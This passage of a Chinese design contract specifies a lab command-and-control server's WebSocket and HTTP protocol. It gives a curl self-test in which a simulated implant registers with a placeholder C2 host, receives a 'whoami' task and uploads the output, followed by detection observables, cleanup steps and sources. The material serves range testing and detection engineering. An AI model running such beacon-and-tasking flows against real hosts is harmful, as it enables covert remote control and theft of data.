- 控制帧与心跳：Ping（`0x9`）/Pong（`0xA`）/Close（`0x8`）载荷 ≤125 字节且不得分片；收到 Ping 必须原样回 Pong；服务端可周期性发 Ping 作为心跳。关闭握手按 RFC 6455：收到 Close 且未发过则回 Close，双方收发后关闭 TCP。
- 业务语义（register 之后）：
  - `beacon` 信封：等价 `/poll`；`data` 可带 `status`/`load`/`last_rc`（`ack_tid` 为可选兼容字段，只记日志，不替代 `status`）与可选 `wait`（0–30 秒，默认 0）；最小间隔与限流同 4.4 节。有任务时服务端发送一条 `task` 文本帧（等价 200）；等待期内无任务时不发送任何帧（等价 204 空响应，客户端以本地计时判定本轮空）；间隔不足或超配额时发送 `error` 信封 `E_RATE_LIMIT`（客户端退避后重试）。
  - `result` 信封：等价 `/result`；`rc≠0` 仍回 `ack` 且 `task_state="failed"`；未收齐回 `ack`（`received_chunks`/`total`），收齐回 `ack`（`received`/`task_state`）；冲突回 `error` 信封 `E_FRAG`，未知 `tid` 回 `error` 信封 `E_NOT_FOUND`，任务属于其他 `sid` 回 `error` 信封 `E_PERM`，`expired` 回 `error` 信封 `E_TIMEOUT`，请求体/消息超限以 `1009` 关闭。
  - `error` 信封：字段同第 1.6 节（顶层 `rc`/`err`，`data` 为说明字符串）；WS 没有 HTTP 状态码，错误语义由 `err` 承载。握手阶段的鉴权/路由错误仍用 HTTP 状态码。
  - 会话、任务表、租约与分片重组规则与 HTTP 共用同一套服务端状态：同一 `sid` 的任务可经 HTTP 或 WS 任一通道取走，`tid` 全局唯一；WS 断开不使会话 `closed`，仍按 `3 × interval` 判 `stale`。

| WebSocket 关闭码 | 含义与触发 |
| --- | --- |
| `1000` | 正常关闭（任一方主动 Close） |
| `1002` | 协议错误：未掩码客户端帧、RSV/opcode 非法、二进制帧长度前缀非法、服务端帧被掩码 |
| `1007` | 文本帧载荷不是合法 UTF-8 |
| `1008` | 策略违规：首帧 register 失败/超时、令牌无效、权限不足 |
| `1009` | 消息过大：单条消息载荷超过 `<MAX_FRAME>` |
| `1011` | 服务端内部错误，无法继续处理当前连接 |

## 11. curl 自检序列

前提：隔离靶场服务端已按第 9 节配置 `<TLS_CA>`、`<TLS_CERT>`、`<TLS_KEY>` 与 `<AUTH_TOKEN>` 并监听 `https://<C2_HOST>:<C2_PORT><URI>`；本机有 curl 8.x 与 `<TLS_CA>`；测试会话 `interval=30`、`jitter=20`；队列初始为空。所有命令用 `--cacert "<TLS_CA>"` 校验证书链；仅在隔离靶场无法导入 `<TLS_CA>` 时可以把 `--cacert "<TLS_CA>"` 换成 `-k`（风险见 9.4 节），真实环境禁止。命令中的 `<...>` 占位在 Bash 下已加双引号或放在单引号 JSON 内，复制时替换为实际值；JSON 中的时间戳为虚构示例值，可按当前 Unix 毫秒更新（服务端只记录 `ts`，不做时间窗校验）。

自检顺序与预期：

| 步骤 | 动作 | 预期 HTTP | 关键输出 |
| --- | --- | --- | --- |
| 1 | `GET <URI>/healthz` | 200 | `{"status":"ok","version":"1.0"}`，无需令牌 |
| 2 | 无令牌 `POST <URI>/register` | 401 | `WWW-Authenticate: Bearer realm="cskf"`；`error` 信封 `err="E_AUTH"`、`rc=4` |
| 3 | 带令牌 `POST <URI>/register` | 200 | `sid`（16 位十六进制，记作 `<SESSION_ID>`）、`interval=30`、`jitter=20`、`max_frame=1048576`、`lease_seconds=60` |
| 4 | `POST <URI>/poll`（空队列） | 204 | 无响应体；表示无待取任务 |
| 5 | `POST <URI>/operator/tasks` | 201 | `Location: <URI>/operator/tasks/<TASK_ID>`；`{"tid":"<TASK_ID>","state":"pending"}` |
| 6 | 间隔 ≥15 秒后 `POST <URI>/poll` | 200 | `task` 信封，`tid="<TASK_ID>"`，`data.command="whoami"`；不足 15 秒将得 `429 E_RATE_LIMIT` |
| 7a | `POST <URI>/result` 分片 `seq=0,total=2` | 202 | `ack` 信封 `data={"received_chunks":1,"total":2}` |
| 7b | `POST <URI>/result` 分片 `seq=1,total=2` | 200 | `ack` 信封 `data={"received":true,"task_state":"completed"}` |
| 8 | `GET <URI>/operator/tasks/<TASK_ID>` | 200 | `task.state="completed"`、`rc=0`、`err="E_OK"`、`result_bytes=17`、`result.data="lab-win01\\labuser"` |
| 9 | 错误令牌 `GET <URI>/operator/sessions` | 401 | `WWW-Authenticate: Bearer realm="cskf", error="invalid_token"`；`error` 信封 `err="E_AUTH"`、`rc=4` |

步骤 1（健康检查）：

```bash
curl -sS --cacert "<TLS_CA>" -i \
  "https://<C2_HOST>:<C2_PORT><URI>/healthz"
```

预期：状态行 `HTTP/1.1 200 OK`（或 HTTP/2 等价状态行），`Content-Type: application/json; charset=utf-8`，响应体 `{"status": "ok", "version": "1.0"}`。

步骤 2（无令牌注册 → 401）：

```bash
curl -sS --cacert "<TLS_CA>" -i \
  -H 'Content-Type: application/json; charset=utf-8' \
  -d '{"v":1,"implant_id":"imp-lab-0001","hostname":"lab-win01","username":"labuser","os":"windows","arch":"x64","pid":4321,"interval":30,"jitter":20}' \
  "https://<C2_HOST>:<C2_PORT><URI>/register"
```

预期 `HTTP/1.1 401 Unauthorized`，响应头 `WWW-Authenticate: Bearer realm="cskf"`，响应体为：

```json
{"v":1,"type":"error","sid":"","tid":"","seq":0,"total":1,"enc":"utf8","ts":1797897600000,"rc":4,"err":"E_AUTH","data":"missing bearer token"}
```

步骤 3（带令牌注册 → 200，记下 `sid` 作为 `<SESSION_ID>`）：

```bash
curl -sS --cacert "<TLS_CA>" -w '\nHTTP %{http_code}\n' \
  -H "Authorization: Bearer <AUTH_TOKEN>" \
  -H 'Content-Type: application/json; charset=utf-8' \
  -d '{"v":1,"implant_id":"imp-lab-0001","hostname":"lab-win01","username":"labuser","os":"windows","arch":"x64","pid":4321,"interval":30,"jitter":20}' \
  "https://<C2_HOST>:<C2_PORT><URI>/register"
```

预期 `HTTP 200`，响应体：

```json
{"v":1,"sid":"<SESSION_ID>","interval":30,"jitter":20,"max_frame":1048576,"server_ts":1797897600123,"lease_seconds":60}
```

把响应中的 `sid` 值记作 `<SESSION_ID>`（应为 16 位小写十六进制），供后续命令替换。

步骤 4（空队列轮询 → 204）：

```bash
curl -sS --cacert "<TLS_CA>" -w 'HTTP %{http_code}\n' \
  -H "Authorization: Bearer <AUTH_TOKEN>" \
  -H 'Content-Type: application/json; charset=utf-8' \
  -d '{"v":1,"type":"beacon","sid":"<SESSION_ID>","tid":"","seq":0,"total":1,"enc":"json","ts":1797897601000,"data":{"status":"idle","load":12.5,"last_rc":0}}' \
  "https://<C2_HOST>:<C2_PORT><URI>/poll"
```

预期：仅输出 `HTTP 204`，没有任何响应体。若此前队列已有任务则返回 200 + `task` 信封（说明测试环境不干净，清空任务后重试）。

步骤 5（操作端入队任务 → 201，记下 `tid` 作为 `<TASK_ID>`）：

```bash
curl -sS --cacert "<TLS_CA>" -w '\nHTTP %{http_code}\n' \
  -H "Authorization: Bearer <AUTH_TOKEN>" \
  -H 'Content-Type: application/json; charset=utf-8' \
  -d '{"sid":"<SESSION_ID>","command":"whoami","args":[],"timeout_s":30}' \
  "https://<C2_HOST>:<C2_PORT><URI>/operator/tasks"
```

预期 `HTTP 201`，响应头含 `Location: <URI>/operator/tasks/<TASK_ID>`，响应体：

```json
{"tid":"<TASK_ID>","state":"pending"}
```

把 `tid` 记作 `<TASK_ID>`。

步骤 6（再次轮询 → 200 取到任务；与步骤 4 的 `/poll` 间隔至少 `max(1, floor(30/2)) = 15` 秒，不足会得到 `429 E_RATE_LIMIT` 与 `Retry-After`）：

```bash
curl -sS --cacert "<TLS_CA>" -w '\nHTTP %{http_code}\n' \
  -H "Authorization: Bearer <AUTH_TOKEN>" \
  -H 'Content-Type: application/json; charset=utf-8' \
  -d '{"v":1,"type":"beacon","sid":"<SESSION_ID>","tid":"","seq":0,"total":1,"enc":"json","ts":1797897616000,"data":{"status":"idle","load":12.5,"last_rc":0}}' \
  "https://<C2_HOST>:<C2_PORT><URI>/poll"
```

预期 `HTTP 200`，响应体：

```json
{"v":1,"type":"task","sid":"<SESSION_ID>","tid":"<TASK_ID>","seq":0,"total":1,"enc":"json","ts":1797897616010,"data":{"command":"whoami","args":[],"timeout_s":30}}
```

步骤 7a（结果分片 1/2 → 202；`data` 为 `lab-win01\`）：

```bash
curl -sS --cacert "<TLS_CA>" -w '\nHTTP %{http_code}\n' \
  -H "Authorization: Bearer <AUTH_TOKEN>" \
  -H 'Content-Type: application/json; charset=utf-8' \
  -d '{"v":1,"type":"result","sid":"<SESSION_ID>","tid":"<TASK_ID>","seq":0,"total":2,"enc":"utf8","ts":1797897617000,"rc":0,"err":"E_OK","data":"lab-win01\\"}' \
  "https://<C2_HOST>:<C2_PORT><URI>/result"
```

预期 `HTTP 202`，响应体：

```json
{"v":1,"type":"ack","sid":"<SESSION_ID>","tid":"<TASK_ID>","seq":0,"total":1,"enc":"json","ts":1797897617012,"data":{"received_chunks":1,"total":2}}
```

步骤 7b（结果分片 2/2 → 200 完整回执；`data` 为 `labuser`）：

```bash
curl -sS --cacert "<TLS_CA>" -w '\nHTTP %{http_code}\n' \
  -H "Authorization: Bearer <AUTH_TOKEN>" \
  -H 'Content-Type: application/json; charset=utf-8' \
  -d '{"v":1,"type":"result","sid":"<SESSION_ID>","tid":"<TASK_ID>","seq":1,"total":2,"enc":"utf8","ts":1797897617040,"rc":0,"err":"E_OK","data":"labuser"}' \
  "https://<C2_HOST>:<C2_PORT><URI>/result"
```

预期 `HTTP 200`，响应体：

```json
{"v":1,"type":"ack","sid":"<SESSION_ID>","tid":"<TASK_ID>","seq":0,"total":1,"enc":"json","ts":1797897617055,"data":{"received":true,"task_state":"completed"}}
```

不分片的替代做法：若跳过 7a、7b，用单帧 `"seq":0,"total":1,"enc":"utf8","rc":0,"err":"E_OK","data":"lab-win01\\labuser"` 提交同一任务，直接返回 `HTTP 200` 与 `{"received":true,"task_state":"completed"}`；也可把 `"rc":0,"err":"E_OK"` 改为 `"rc":1,"err":"E_ARG"` 验证“任务记 failed、回执仍 200 且 `task_state="failed"`”。

步骤 8（操作端查任务 → 200 completed）：

```bash
curl -sS --cacert "<TLS_CA>" -w '\nHTTP %{http_code}\n' \
  -H "Authorization: Bearer <AUTH_TOKEN>" \
  "https://<C2_HOST>:<C2_PORT><URI>/operator/tasks/<TASK_ID>"
```

预期 `HTTP 200`，响应体字段：`task.tid="<TASK_ID>"`、`task.state="completed"`、`task.attempts=1`、`task.rc=0`、`task.err="E_OK"`、`task.result_bytes=17`、`task.result_sha256="038657c4a2f6621eaded33b187e88a5c481f47618ab63db809dd82d817300494"`、`result.enc="utf8"`、`result.data="lab-win01\\labuser"`。

步骤 9（错误令牌访问操作端 → 401）：

```bash
curl -sS --cacert "<TLS_CA>" -i \
  -H "Authorization: Bearer wrong-token" \
  "https://<C2_HOST>:<C2_PORT><URI>/operator/sessions"
```

预期 `HTTP/1.1 401 Unauthorized`，响应头 `WWW-Authenticate: Bearer realm="cskf", error="invalid_token"`，响应体为 `error` 信封且 `err="E_AUTH"`、`rc=4`、`data` 为说明字符串。

补充自检（可选）：用正确令牌调用 `GET <URI>/operator/sessions` 应得 200 且 `sessions` 列表含 `<SESSION_ID>`、`state="active"`、`last_task_seq=1`；用正确令牌重复步骤 7b 的同一分片应得 200 + `task_state="completed"`（幂等，不重复计入）；把步骤 7a 的 `data` 改为 `"lab-win00\\"` 后重复同一 `seq` 应得 `409 E_FRAG`。

## 12. 联网核对（官方文档与 RFC）

核对日期：2026-12-22。核对方式：直接抓取官方页面；RFC 9110 全文页在 §6.4 后被截断，状态码名称与定义章节经 IANA 官方 HTTP Status Code Registry 逐项核对，429 经 RFC 6585 原文核对，401/204/Bearer/TLS/WebSocket/DNS 条款经对应 RFC 原文或官方手册核对。

| 来源（官方 URL） | 核对条款 | 结论 |
| --- | --- | --- |
| RFC 9110《HTTP Semantics》：<https://www.rfc-editor.org/rfc/rfc9110.html>；IANA HTTP Status Code Registry：<https://www.iana.org/assignments/http-status-codes/http-status-codes.xhtml>（最后更新 2026-12-08） | 状态码注册名称与章节：200 OK（§15.3.1）、201 Created（§15.3.2）、202 Accepted（§15.3.3）、204 No Content（§15.3.5）、400 Bad Request（§15.5.1）、401 Unauthorized（§15.5.2）、404 Not Found（§15.5.5）、409 Conflict（§15.5.10）、413 Content Too Large（§15.5.14）、503 Service Unavailable（§15.6.4）；§6.4.1 明确 1xx、204、304 不含内容 | 名称、章节与引用与 IANA 注册表一致；204 响应不含响应体；201 用于创建资源；202 表示已接受而处理未完成；401 要求 `WWW-Authenticate`；413 可视为请求内容过大并关闭连接；503 为临时过载/维护；429 不在 RFC 9110，引用 RFC 6585 |
| RFC 6585《Additional HTTP Status Codes》：<https://www.rfc-editor.org/rfc/rfc6585.html> | §4 429 Too Many Requests | 429 表示单位时间请求过多（限流），响应表示应说明情况，可带 `Retry-After`；缓存不得存储 429 响应 |
| RFC 6750《Bearer Token Usage》：<https://www.rfc-editor.org/rfc/rfc6750.html> | §2.1 Authorization 头；§3 401 与 `WWW-Authenticate: Bearer`；§2.3/§5.3 令牌不得放 URL 的建议；§5 TLS 与证书链校验 | 客户端用 `Authorization: Bearer <token>` 发送令牌，资源服务器必须支持；无凭证或令牌无效时返回 401 并带 `WWW-Authenticate: Bearer`（令牌无效可带 `error="invalid_token"`）；Bearer 令牌必须经受 TLS 保护且客户端应校验证书链；不应把令牌放在查询参数 |
| RFC 8446《TLS 1.3》：<https://www.rfc-editor.org/rfc/rfc8446.html> | 版本协商与 `supported_versions`、降级保护、记录层 | TLS 1.3 以 `supported_versions` 扩展协商，可与 TLS 1.2 回退协商到共同版本；`HelloRetryRequest`/ServerHello 含降级保护值；TLS 1.3 删除静态 RSA/DH 密钥交换与非 AEAD 套件，强制套件为 `TLS_AES_128_GCM_SHA256`、`TLS_AES_256_GCM_SHA384`、`TLS_CHACHA20_POLY1305_SHA256`；不允许 TLS 1.2 重协商升级到 TLS 1.3 |
| RFC 6455《The WebSocket Protocol》：<https://www.rfc-editor.org/rfc/rfc6455.html> | §4.2 握手（`Upgrade: websocket`、`Connection: Upgrade`、`Sec-WebSocket-Key`/`Accept`、非 101 则握手未完成）；§5.1 掩码；§5.2 帧与 opcode；§5.5 控制帧；§5.6 文本帧 UTF-8 | 握手基于 HTTP/1.1 Upgrade，成功返回 101 与 `Sec-WebSocket-Accept`；数据帧 opcode `0x1` 文本 / `0x2` 二进制；客户端到服务端帧必须掩码、服务端帧不得掩码；控制帧载荷 ≤125 字节且不得分片；文本帧载荷须为合法 UTF-8 |
| RFC 1035《Domain Names - Implementation and Specification》：<https://www.rfc-editor.org/rfc/rfc1035.html> | §2.3.4 标签/域名长度；§3.3.14 TXT RDATA；§4.2.1 UDP 53；§4.2.2 TCP 53 | 标签 ≤63 octets、域名 ≤255 octets；TXT RDATA 为 1 个或多个 `<character-string>`，每个内容 ≤255 octets；UDP DNS 报文 ≤512 octets，超长截断置 TC 位；TCP DNS 消息前有 2 字节长度前缀 |
| OpenSSL 3.0 手册 `openssl-req(1)`：<https://docs.openssl.org/3.0/man1/openssl-req/>；`openssl-x509(1)`：<https://docs.openssl.org/3.0/man1/openssl-x509/> | `-x509`、`-newkey`、`-noenc`、`-addext`、`-CA`/`-CAkey`/`-CAcreateserial`、`-copy_extensions`、`-fingerprint`、`-sha256`、`-noout` | `-addext` 仅在 `openssl req` 可用，`openssl x509` 不可用；`-nodes` 自 3.0 起废弃改用 `-noenc`；`-copy_extensions copy` 在 `-req` 转换时复制 CSR 扩展；`-CAcreateserial` 在序列号文件不存在时创建；`-fingerprint` 默认 SHA-1，需显式 `-sha256` 得 SHA-256 指纹 |

- 上述 RFC 与 OpenSSL 文档页面由 WebFetch 直接抓取；RFC 9110 HTML/TXT 抓取在 §6 附近截断，状态码名称与章节号由 IANA 注册表逐项核对，202/401/409/413/503 语义另经搜索结果片段与 RFC 原文引文交叉确认；RFC 6455 抓取在 §7.1 前截断，关闭码语义由 RFC 6455 §7.4.1 引用交叉核对。
- 库内 Sliver、Caldera 只作为设计对照（见第 16 节链接），未运行其服务端，不声称与任何框架在线兼容。

## 13. 口径同步记录（2026-12-22）

D02（公共约定）、D03（协议与帧格式约定）与本文（D04）已于 2026-12-22 按同一口径对齐，原差异表删除。已统一项：

- `/register` 采用本文第 3 节的独立 JSON 对象（请求 `v`/`implant_id`/`hostname`/`username`/`os`/`arch`/`pid`/`interval?`/`jitter?`/`public_key?`，响应 `v`/`sid`/`interval`/`jitter`/`max_frame`/`server_ts`/`lease_seconds`），鉴权为预共享 `<AUTH_TOKEN>`，不签发 `session_token`；D03 其余植入体端点使用 D03 信封。
- 错误响应体统一为 D03 第 6 节的 `error` 信封：顶层 `v`/`type="error"`/`sid`/`tid`/`seq=0`/`total=1`/`enc="utf8"`/`ts`/`rc`（0–4 分类值，必填，与 `err` 分类一致）/`err`（大写短码，非 `E_OK`）/`data`（单行 UTF-8 说明字符串，≤256 字符，不含令牌与载荷）；不再使用 `data.code`/`data.msg` 或嵌套 `rc`。
- HTTP 状态码映射三处一致：`E_OK`→200（`/poll` 无任务 204）、`E_ARG`→400、`E_NET` 无 HTTP 状态（客户端本地）、`E_VERIFY`→400、`E_PERM`→401、`E_FRAME`→413（仅帧/请求体超过 `<MAX_FRAME>`；流式通道长度前缀非法或 `N=0` 时断开并记 `E_FRAME`，无 HTTP 状态）、`E_VERSION`→400、`E_TYPE`→400、`E_JSON`→400（含 HTTP 空请求体）、`E_FRAG`→409（分片/重组错误，含累计或重组载荷超过 64 MiB）、`E_AUTH`→401、`E_TIMEOUT`→409（仅服务端任务租约过期/重投冲突；重组 120 秒超时只清理缓冲并写 `task.err`，不单独回 409）、`E_NOT_FOUND`→404、`E_RATE_LIMIT`→429、`E_INTERNAL`→503。
- `rc` 只取 0–4 并与 D02 第 5.1 节退出码分类一致；短码以字符串 `err` 传递，没有数值编号。`<MAX_FRAME>` 默认 1048576、范围 1024–4194304（4 MiB 硬上限）；`<MAX_CHUNK>` 默认 65536；`<LEASE_SECONDS>` 默认 60；`<MAX_ATTEMPTS>` 默认 3；`<TLS_PIN_SHA256>` 默认空；`<INSECURE>` 默认 `false`；均已在 D02 第 2.2 节列出。
- `<SESSION_ID>`/`<TASK_ID>` 为 16 位小写十六进制或 `""`（D02 默认示例 `a1b2c3d4e5f60718`/`0f1e2d3c4b5a6978`）；`/poll` 的 `beacon.data` 为 `status`/`load`/`last_rc`（`ack_tid` 为可选兼容字段，D04 接受并记日志）；`task.data` 为 `command`/`args`/`timeout_s`；`/result` 回执为未收齐 202 + `ack` 信封 `data={"received_chunks":n,"total":m}`、收齐 200 + `ack` 信封 `data={"received":true,"task_state":"completed"|"failed"}`（`rc≠0` 仍 200 且 `task_state="failed"`）；操作端端点为 `POST <URI>/operator/tasks`、`GET <URI>/operator/sessions`、`GET <URI>/operator/tasks/<TASK_ID>`、`GET <URI>/healthz`。
- DNS 记录语义按第 10.1 节；DNS 标签布局与 TTL 尚未锁定，在 R-C2X-61/96 写卡时确定（真实缺口，不是口径冲突）。

## 14. 预期行为与失败分支

- 正常链路：`register` 200 取得 `sid` → `/poll` 无任务返回 204（空队列）→ 操作端 `POST /operator/tasks` 201 入队 → `/poll`（不早于 `poll_min_gap_s`）200 取 `task` → 植入体执行后 `/result` 单帧 200（或分片先 202、收齐 200）→ `GET /operator/tasks/<TASK_ID>` 200 见 `completed`。
- `rc≠0`：`/result` 仍返回 200 `ack`，`task_state="failed"`，任务表 `rc`、`err` 记录结果短码；操作端查询可见 `failed` 与载荷。
- 投递失败：`/poll` 取走后 60 秒无结果 → 租约到期回 `pending`，下次投递 `attempts+1`；第 3 次到期后 `expired`（`rc=2`、`err="E_TIMEOUT"`），之后迟到的结果返回 `409 E_TIMEOUT`。
- 分片异常：未收齐 202；重复相同分片幂等；冲突分片或头部不一致 409 `E_FRAG` 且不覆盖原缓冲；120 秒未收齐 → 任务 `failed`、`err="E_TIMEOUT"`，不单独回 409；超过 64 MiB → 409 `E_FRAG` 并置 `failed`（`rc=3`、`err="E_FRAG"`）。
- 鉴权与限流：缺少/错误令牌 401 `E_AUTH`（`WWW-Authenticate`）；任务属于其他 `sid` 401 `E_PERM`；轮询过快 429 `E_RATE_LIMIT`（`Retry-After`）；请求体超限 413 `E_FRAME`；未知路径、未知或 `closed` 的 `sid`、未知 `tid` 404 `E_NOT_FOUND`；服务关闭/内部错误 503 `E_INTERNAL`。
- 会话状态：超过 `3 × interval` 无任何有效请求 → `stale`（仍可 `poll`/`result`，操作端列表可见）；`closed` 后 `poll`/`result`/入队均 404，直到同 `implant_id` 重新 `register` 复用 `sid` 恢复 `active`。
- 不改变业务语义的容错：`ts` 与服务端时钟偏差不导致拒绝（只记日志）；未知 JSON 字段忽略；客户端 `interval`/`jitter` 在合法范围内原样生效，越界 400 `E_ARG`（不静默钳制）。

## 15. 对应检测观测

本契约只描述服务端应产生的可观测行为，未在真实网络运行；下表是检测与联调时的预期观测点，命中判断需结合画面外的资产与业务白名单。

- 网络与代理观测：到 `<C2_HOST>:<C2_PORT>` 的周期性 HTTPS 请求，`/register` 仅在启动或重连时出现，之后按 `interval ± jitter` 重复 `/poll`（无任务 204、有任务 200 且响应体突增）；`/result` 在任务后出现 202/200，分片时同一 `tid` 多次 POST。TLS 观测含 ALPN（`h2`/`http/1.1`）、SNI `<C2_HOST>`、证书 SAN 与 SHA-256 指纹（`<TLS_CA>` 签发的自签链是非公共 CA 特征）、JA3/JA4 客户端指纹；服务端日志/代理日志含 `remote_addr`、路径与响应长度。
- 端点侧观测：`401`（无令牌/错误令牌、`WWW-Authenticate: Bearer`）、`429`（`Retry-After`）、`413`、`409`、`404` 的集中出现；`/operator/*` 的成功请求在同机或管理网段出现；`/healthz` 轮询（联调/监控）；`/ws` 的 `GET .../ws` 101 升级与后续文本帧（或二进制长度前缀帧）连接时长。
- DNS 观测：同一 `sid` 周期性的 TXT 查询、长且高熵的 QNAME、NXDOMAIN/空 TXT 与任务下发时 TXT 应答增大；递归解析器与出口 DNS 日志需保留完整 QNAME 与 RCODE。
- 日志关联：服务端 JSON Lines 中的 `event`（`auth.fail`、`poll.rate_limit`、`task.expired`、`result.frag`、`operator.enqueue`）与 `request_id` 可把一次请求的客户端/代理/服务端记录串起来；`session_id`/`task_id` 对应 `sid`/`tid`。
- ATT&CK 对照：T1071.001（Web 协议）、T1071.004（DNS）、T1573.001（TLS 加密通道）；写卡时按库内检测资料核对并回填。库内可衔接资料见 [控制通道审计隔离与停止条件.md](../../控制通道审计隔离与停止条件.md)、[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 与 [README](../../README.md)。库内 Sliver/Caldera 对照只用于理解设计差异：Sliver 的 HTTP/DNS 信封与编码见 `Sliver/server/c2/http.go`、`dns.go`、`envelope_reader.go`，Caldera 的接触点见 `Caldera/app/contacts/contact_http.py`、`contact_websocket.py`、`contact_dns.py`（均为静态阅读，未运行，不声称兼容）。

## 16. 清理与回滚

- 停止服务端进程（前台 Ctrl+C 或结束自建进程/服务），确认 `<C2_PORT>` 不再监听；若为联调临时起的监听，同时关闭反向代理/端口转发规则。
- 清空测试数据：删除本地会话/任务/结果存储（内存实现随进程退出清空；文件或 SQLite 实现删除测试库文件或执行 `DELETE FROM results; DELETE FROM tasks; DELETE FROM sessions;`），确认重新启动后 `GET <URI>/operator/sessions` 返回空列表、`/poll` 返回 204。
- 删除生成的实验证书与密钥（占位符替换后的实际路径）：`<TLS_CA>`、`<TLS_CA>.key`、`<TLS_CA>.srl`、`<TLS_CERT>`、`<TLS_CERT>.csr`、`<TLS_KEY>`；从测试客户端信任库或 `tls_ca` 配置中移除 `<TLS_CA>`，并清空 `tls_pin_sha256`。验证 `curl --cacert "<TLS_CA>" "https://<C2_HOST>:<C2_PORT><URI>/healthz"` 因文件删除或连接关闭而失败。
- 轮换 `<AUTH_TOKEN>`（重新生成并只经环境变量/未入库配置注入，旧令牌作废），删除任何含令牌或证书路径的临时 curl 记录与日志；不保留 `request_id` 之外的客户端隐私数据。
- 回滚检查：确认未改动生产配置、系统信任库与防火墙规则；若曾设置 `insecure=true` 或使用 `-k`，确认配置与命令未进入模板或脚本；确认仓库与工作目录中无证书、私钥、日志与测试数据文件残留。

## 17. 来源与许可

### 库内文档与对照文件

- [数据契约.md](../../../../../项目文档/数据契约.md)：代码卡格式、收尾四节与写入边界。
- [写作规范.md](../../../../../项目文档/写作规范.md)：写法与出处要求。
- [公共约定.md](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符注入、环境变量 `CSKF_`、日志字段、退出码与短码分类。
- [协议与帧格式约定.md](../协议与帧格式约定.md)（R-C2X-D03）：信封字段、传输层帧、分片规则与非法帧处理；本文与其口径已对齐，同步记录见第 13 节。
- [控制通道与远程任务代码卡 README](../README.md)：目录导航与交付状态。
- [控制通道审计隔离与停止条件.md](../../控制通道审计隔离与停止条件.md)、[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)：检测观测衔接资料。
- Sliver 对照（静态阅读，未运行）：[http.go](../../Sliver/server/c2/http.go)、[dns.go](../../Sliver/server/c2/dns.go)、[envelope_reader.go](../../Sliver/server/c2/envelope_reader.go)、[Sliver 架构与 C2 配置拆解](../../Sliver架构与C2配置拆解.md)。上游 `BishopFox/sliver` 提交 `42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819`，GPL-3.0，取得 2026-12-20；本文只链接其原文，不复制其代码。
- Caldera 对照（静态阅读，未运行）：[contact_http.py](../../Caldera/app/contacts/contact_http.py)、[contact_websocket.py](../../Caldera/app/contacts/contact_websocket.py)、[contact_dns.py](../../Caldera/app/contacts/contact_dns.py)、[Caldera 能力链与 adversary 配置注释](../../Caldera能力链与adversary配置注释.md)。上游 `mitre/caldera` 提交 `c6de8f6ae31e4913e7fe7903cf04e6923bb0296b`，Apache-2.0，取得 2026-12-20；不复制其代码。
- 上述框架与本契约无兼容性声明；本文的 API、字段、表结构与示例均为自研约定。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| RFC Editor：RFC 9110 HTTP Semantics | <https://www.rfc-editor.org/rfc/rfc9110.html> | 200/201/202/204/400/401/404/409/413/503 名称与语义、401 `WWW-Authenticate`、204 无内容 |
| IANA HTTP Status Code Registry | <https://www.iana.org/assignments/http-status-codes/http-status-codes.xhtml> | 状态码名称、定义章节与引用 RFC（最后更新 2026-12-08） |
| RFC Editor：RFC 6585 Additional HTTP Status Codes | <https://www.rfc-editor.org/rfc/rfc6585.html> | §4：429 Too Many Requests、可选 `Retry-After` |
| RFC Editor：RFC 6750 Bearer Token Usage | <https://www.rfc-editor.org/rfc/rfc6750.html> | Bearer 头语法、401 与 `WWW-Authenticate`、TLS 与证书链校验、令牌不放入 URL |
| RFC Editor：RFC 8446 TLS 1.3 | <https://www.rfc-editor.org/rfc/rfc8446.html> | `supported_versions` 协商与 TLS 1.2 回退、降级保护、TLS 1.3 强制密码套件 |
| RFC Editor：RFC 6455 The WebSocket Protocol | <https://www.rfc-editor.org/rfc/rfc6455.html> | HTTP/1.1 Upgrade/101、`Sec-WebSocket-Accept`、文本/二进制 opcode、客户端掩码、控制帧限制 |
| RFC Editor：RFC 1035 Domain Names | <https://www.rfc-editor.org/rfc/rfc1035.html> | 标签 ≤63 octets、域名 ≤255 octets、TXT `<character-string>` ≤255 octets、UDP 512、TCP 长度前缀 |
| RFC Editor：RFC 8259 JSON | <https://www.rfc-editor.org/rfc/rfc8259.html> | UTF-8、无 BOM、对象键唯一、禁止 NaN/Infinity（D03 引用口径） |
| RFC Editor：RFC 4648 Base16/Base32/Base64 | <https://www.rfc-editor.org/rfc/rfc4648.html> | 标准 Base64 带填充、Base32 字母表 `A–Z2–7`（D03 引用口径） |
| OpenSSL 3.0 手册：`openssl-req(1)` | <https://docs.openssl.org/3.0/man1/openssl-req/> | `-x509`、`-newkey`、`-noenc`、`-addext`、`-CA`/`-CAkey` |
| OpenSSL 3.0 手册：`openssl-x509(1)` | <https://docs.openssl.org/3.0/man1/openssl-x509/> | `-req`、`-CA`/`-CAkey`/`-CAcreateserial`、`-copy_extensions`、`-fingerprint`/`-sha256`/`-noout` |

### 许可

本文为项目原创内容，采用 MIT 许可，编写日期 2026-12-22。文中 RFC 编号、标准标题、工具名称与 URL 归各自发布方所有，仅作出处标注；Sliver（GPL-3.0）与 Caldera（Apache-2.0）等上游材料只以相对链接引用，未复制代码，其许可与署名义务由原文及库内来源说明承担。示例中的 `sid`、`tid`、时间戳、主机名、用户名与地址均为虚构测试值。

取得日期：2026-12-22。
